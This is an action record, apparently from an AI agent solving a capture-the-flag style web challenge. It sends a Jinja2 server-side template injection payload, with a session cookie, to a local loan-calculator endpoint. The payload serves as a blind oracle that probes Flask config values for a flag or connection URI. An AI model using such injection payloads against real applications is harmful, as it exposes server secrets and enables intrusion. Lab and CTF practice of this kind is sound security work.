# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; output 149 means the URI-containing config key's value contains '/' (path indicator, likely flag file path or connection URI); output 49 means value has no slash (could be plain flag string or URI without path)","directly_call_identifier":"uri_key_value_slash_oracle","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","keyword":"49","method":"GET","query-params":"principal={%for k in config%}{%if 'URI' in k%}{%if '/' in ('%(' ~ k ~ ')s' % config)%}{%print(1)%}{%endif%}{%endif%}{%endfor%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

